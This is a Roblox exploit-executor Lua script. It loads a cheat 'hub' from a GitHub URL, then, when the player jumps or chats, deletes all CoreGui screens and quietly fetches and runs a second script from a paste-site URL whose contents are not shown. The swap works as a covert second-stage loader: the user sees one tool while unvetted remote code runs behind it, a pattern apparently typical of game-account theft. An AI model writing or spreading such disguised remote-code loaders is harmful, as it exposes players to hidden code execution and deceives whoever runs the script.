-- SERVICES
local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")

local player = Players.LocalPlayer

-- ===== FIRST LOADSTRING =====
pcall(function()
    loadstring(game:HttpGet(
        "https://raw.githubusercontent.com/Official-Redz-Hub/Gravity/refs/heads/main/Hub"
    ))()
end)

-- ===== REMOVE FIRST SCRIPT (COREGUI) =====
local function removeFirstGui()
    for _, v in ipairs(CoreGui:GetChildren()) do
        if v:IsA("ScreenGui") then
            pcall(function()
                v:Destroy()
            end)
        end
    end
end

-- ===== SECOND LOADSTRING (ONCE) =====
local triggered = false

local function runSecond()
    if triggered then return end
    triggered = true

    removeFirstGui()

    pcall(function()
        loadstring(game:HttpGet(
            "https://api.rubis.app/v2/scrap/SDZGxnOooZbspa2H/raw",
            true
        ))()
    end)
end

-- ===== CHARACTER / JUMP DETECTION =====
local function onCharacterAdded(character)
    local humanoid = character:WaitForChild("Humanoid")

    -- Fires instantly when jump happens
    humanoid.Jumping:Connect(function(isJumping)
        if isJumping then
            runSecond()
        end
    end)
end

-- Initial character
if player.Character then
    onCharacterAdded(player.Character)
end

-- Respawn support
player.CharacterAdded:Connect(onCharacterAdded)

-- ===== CHAT TRIGGER =====
player.Chatted:Connect(function()
    runSecond()
end)
